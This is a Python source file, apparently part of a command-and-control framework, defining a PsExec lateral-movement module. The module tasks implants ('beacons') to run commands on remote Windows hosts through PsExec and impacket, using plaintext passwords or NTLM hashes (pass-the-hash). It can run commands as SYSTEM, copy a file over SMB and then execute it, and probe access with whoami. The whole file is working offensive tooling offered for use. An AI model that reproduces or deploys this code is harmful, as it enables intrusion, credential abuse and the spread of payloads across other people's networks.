"""
PsExec Execution — Execute commands using PsExec
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class PsExec:
    """
    PsExec execution module
    
    Methods:
    - Execute commands using PsExec
    - Remote process execution
    - Service creation
    - Pass-the-hash support
    """
    
    @staticmethod
    def execute(implant_id: str, target: str, command: str,
                username: Optional[str] = None, password: Optional[str] = None,
                hash_value: Optional[str] = None, domain: str = "") -> Optional[int]:
        """
        Execute command using PsExec
        
        Args:
            implant_id: Beacon ID
            target: Target system
            command: Command to execute
            username: Username (optional)
            password: Password (optional)
            hash_value: NTLM hash (optional)
            domain: Domain name
            
        Returns:
            Task ID or None
        """
        if hash_value:
            # Pass-the-hash with pth-psexec
            return manager.add_task(
                implant_id,
                f'pth-psexec.py {domain}/{username or "Administrator"}@{target} -hashes :{hash_value} "{command}"'
            )
        elif username and password:
            return manager.add_task(
                implant_id,
                f'psexec.py {domain}/{username}:{password}@{target} "{command}"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'psexec.exe \\\\{target} -s -d cmd.exe /c "{command}"'
            )
    
    @staticmethod
    def execute_impacket(implant_id: str, target: str, command: str,
                         username: str = "Administrator", password: Optional[str] = None,
                         hash_value: Optional[str] = None, domain: str = "") -> Optional[int]:
        """
        Execute using impacket's psexec
        
        Args:
            implant_id: Beacon ID
            target: Target system
            command: Command to execute
            username: Username
            password: Password
            hash_value: NTLM hash
            domain: Domain name
            
        Returns:
            Task ID or None
        """
        if hash_value:
            return manager.add_task(
                implant_id,
                f'psexec.py {domain}/{username}@{target} -hashes :{hash_value} "{command}"'
            )
        elif password:
            return manager.add_task(
                implant_id,
                f'psexec.py {domain}/{username}:{password}@{target} "{command}"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'psexec.py {domain}/{username}@{target} "{command}"'
            )
    
    @staticmethod
    def execute_as_system(implant_id: str, target: str, command: str,
                          username: Optional[str] = None, password: Optional[str] = None,
                          hash_value: Optional[str] = None) -> Optional[int]:
        """
        Execute command as SYSTEM using PsExec
        
        Args:
            implant_id: Beacon ID
            target: Target system
            command: Command to execute
            username: Username (optional)
            password: Password (optional)
            hash_value: NTLM hash (optional)
            
        Returns:
            Task ID or None
        """
        if hash_value:
            return manager.add_task(
                implant_id,
                f'pth-psexec.py {username or "Administrator"}@{target} -hashes :{hash_value} -s "{command}"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'psexec.exe \\\\{target} -s -d cmd.exe /c "{command}"'
            )
    
    @staticmethod
    def copy_and_execute(implant_id: str, target: str, local_path: str, remote_path: str, command: str,
                         username: Optional[str] = None, password: Optional[str] = None,
                         hash_value: Optional[str] = None) -> List[Optional[int]]:
        """
        Copy file then execute it via PsExec
        
        Args:
            implant_id: Beacon ID
            target: Target system
            local_path: Local file path
            remote_path: Remote file path
            command: Command to execute
            username: Username (optional)
            password: Password (optional)
            hash_value: NTLM hash (optional)
            
        Returns:
            List of task IDs
        """
        results = []
        
        # Copy file (using SMB)
        from .smb import SMBExec
        copy_task = SMBExec.copy_file(implant_id, target, local_path, remote_path, username, password, hash_value)
        results.append(copy_task)
        time.sleep(1)
        
        # Execute
        exec_task = PsExec.execute(implant_id, target, command, username, password, hash_value)
        results.append(exec_task)
        
        return results
    
    @staticmethod
    def upload_and_execute(implant_id: str, target: str, command: str,
                           username: Optional[str] = None, password: Optional[str] = None,
                           hash_value: Optional[str] = None) -> Optional[int]:
        """
        Upload a file and execute it via PsExec
        
        Args:
            implant_id: Beacon ID
            target: Target system
            command: Command with upload path
            username: Username (optional)
            password: Password (optional)
            hash_value: NTLM hash (optional)
            
        Returns:
            Task ID or None
        """
        return PsExec.execute(implant_id, target, command, username, password, hash_value)
    
    @staticmethod
    def check_access(implant_id: str, target: str, username: Optional[str] = None,
                     password: Optional[str] = None, hash_value: Optional[str] = None) -> bool:
        """
        Check PsExec access to target
        
        Args:
            implant_id: Beacon ID
            target: Target system
            username: Username (optional)
            password: Password (optional)
            hash_value: NTLM hash (optional)
            
        Returns:
            True if access successful
        """
        task_id = PsExec.execute(implant_id, target, "whoami", username, password, hash_value)
        if not task_id:
            return False
        
        time.sleep(2)
        result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
        if result and result[0][0]:
            return "Access denied" not in result[0][0]
        return False
